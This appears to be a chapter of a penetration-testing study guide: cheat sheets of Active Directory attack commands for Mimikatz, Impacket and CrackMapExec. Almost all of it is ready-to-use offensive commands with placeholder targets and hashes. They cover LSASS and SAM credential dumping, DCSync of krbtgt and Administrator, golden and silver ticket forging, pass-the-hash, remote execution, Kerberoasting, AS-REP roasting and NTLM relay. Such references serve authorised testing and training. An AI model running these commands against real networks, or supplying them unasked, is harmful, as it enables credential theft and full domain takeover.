[◀ Prev: Insane Windows Machines](11-insane-machines.md) · [🏠 Index](README.md) · [Next: Credential Attacks & Hash Cracking ▶](13-credential-attacks.md)

---

# 12 · Active Directory Attacks

## 12.1 Full Mimikatz Reference

```bash
.\mimikatz.exe                                  # Run (as Admin/SYSTEM)
privilege::debug                                 # Enable SeDebugPrivilege
token::elevate                                   # Impersonate SYSTEM token

# ── CREDENTIAL DUMPING ───────────────────────────────────────────────
sekurlsa::logonpasswords               # Cleartext + NTLM from LSASS
sekurlsa::wdigest                      # WDigest cleartext (Win7/2008 only)
sekurlsa::msv                          # NTLM hashes only
sekurlsa::kerberos                     # Kerberos credentials + keys
sekurlsa::tickets /export             # Export all Kerberos tickets (.kirbi)

# ── SAM / LSA ────────────────────────────────────────────────────────
lsadump::sam                           # Local SAM hashes
lsadump::lsa /patch                    # LSA secrets
lsadump::secrets                       # LSA secrets (services, tasks)
lsadump::cache                         # Cached domain logon hashes

# ── DCSYNC ───────────────────────────────────────────────────────────
lsadump::dcsync /user:Administrator
lsadump::dcsync /user:krbtgt

lsadump::dcsync /all /csv
lsadump::dcsync /domain:domain.local /user:Administrator /dc:DC01

# ── GOLDEN TICKET ────────────────────────────────────────────────────
kerberos::golden /user:Administrator /domain:domain.local /sid:S-1-5-21-...
/krbtgt:HASH /ptt

# ── SILVER TICKET ────────────────────────────────────────────────────
kerberos::golden /user:Admin /domain:domain.local /sid:S-1-5-21-...
/target:server.domain.local /service:cifs /rc4:MACH_HASH /ptt

# ── PASS THE HASH ────────────────────────────────────────────────────
sekurlsa::pth /user:Administrator /domain:domain.local /ntlm:HASH /run:cmd.exe
```

## 12.2 Full Impacket Suite Reference

```bash
# ── EXECUTION ────────────────────────────────────────────────────────
impacket-psexec    domain.local/user:pass@$TARGET           # SYSTEM via SMB service
impacket-psexec    domain.local/user@$TARGET -hashes :NTLM # PTH
impacket-wmiexec   domain.local/user:pass@$TARGET           # WMI — no service
impacket-smbexec   domain.local/user:pass@$TARGET           # SMB exec (noisy)
impacket-atexec    domain.local/user:pass@$TARGET whoami    # Task scheduler exec

# ── KERBEROS ─────────────────────────────────────────────────────────
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip $TARGET
impacket-ticketer    -nthash KRBTGT -domain-sid SID -domain domain.local Administrator
impacket-getST       domain.local/user -spn cifs/server -hashes :NTLM
impacket-getTGT      domain.local/user:pass
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass domain.local/Administrator@dc01.domain.local

# ── CREDENTIAL DUMPING ───────────────────────────────────────────────
impacket-secretsdump domain.local/user:pass@$TARGET
impacket-secretsdump -just-dc domain.local/user:pass@$TARGET
impacket-secretsdump -just-dc-ntlm domain.local/user:pass@$TARGET
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

# ── AD RECON ─────────────────────────────────────────────────────────
impacket-ldapdomaindump domain.local/user:pass -dc-ip $TARGET
impacket-lookupsid domain.local/user:pass@$TARGET
impacket-rpcdump @$TARGET

# ── SMB ──────────────────────────────────────────────────────────────
impacket-smbclient domain.local/user:pass@$TARGET
impacket-smbserver share /path -smb2support

# ── MSSQL ────────────────────────────────────────────────────────────
impacket-mssqlclient domain.local/user:pass@$TARGET -windows-auth

# ── RELAY ────────────────────────────────────────────────────────────
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

impacket-ntlmrelayx -tf relay_targets.txt -smb2support -i                # Interactive
```

## 12.3 CrackMapExec / NetExec Full Reference

```bash
# ── BASIC AUTH ───────────────────────────────────────────────────────
crackmapexec smb $TARGET
crackmapexec smb $TARGET -u user -p pass
crackmapexec smb $TARGET -u user -H NTLM_HASH
crackmapexec smb $TARGET -u user -p pass --local-auth

# ── ENUMERATION ──────────────────────────────────────────────────────
crackmapexec smb $TARGET -u '' -p '' --shares
crackmapexec smb $TARGET -u user -p pass --users
crackmapexec smb $TARGET -u user -p pass --groups
crackmapexec smb $TARGET -u user -p pass --computers
crackmapexec smb $TARGET -u user -p pass --pass-pol
crackmapexec smb $TARGET -u user -p pass --sessions
crackmapexec smb $TARGET -u user -p pass --loggedon-users
crackmapexec smb $TARGET -u '' -p '' --rid-brute

# ── CREDENTIAL DUMPING ───────────────────────────────────────────────
crackmapexec smb $TARGET -u user -p pass --sam
crackmapexec smb $TARGET -u user -p pass --lsa
crackmapexec smb $TARGET -u user -p pass --ntds
crackmapexec smb $TARGET -u user -p pass -M lsassy
crackmapexec smb $TARGET -u user -p pass -M nanodump

# ── EXECUTION ────────────────────────────────────────────────────────
crackmapexec smb $TARGET -u user -p pass -x 'whoami'
crackmapexec smb $TARGET -u user -p pass -X 'Get-Process'

# ── MODULES ──────────────────────────────────────────────────────────
crackmapexec smb $TARGET -u user -p pass -M gpp_password
crackmapexec smb $TARGET -u user -p pass -M gpp_autologin
crackmapexec smb $TARGET -u user -p pass -M rdp -o ACTION=enable

# ── OTHER PROTOCOLS ──────────────────────────────────────────────────
crackmapexec winrm $TARGET -u user -p pass
crackmapexec rdp   $TARGET -u user -p pass
crackmapexec mssql $TARGET -u sa -p pass -q 'SELECT @@version'
crackmapexec ldap DC_IP -u user -p pass --bloodhound
crackmapexec ldap DC_IP -u user -p pass --kerberoasting kerb.hash
crackmapexec ldap DC_IP -u user -p pass --asreproast asrep.hash
```

---

[◀ Prev: Insane Windows Machines](11-insane-machines.md) · [🏠 Index](README.md) · [Next: Credential Attacks & Hash Cracking ▶](13-credential-attacks.md)
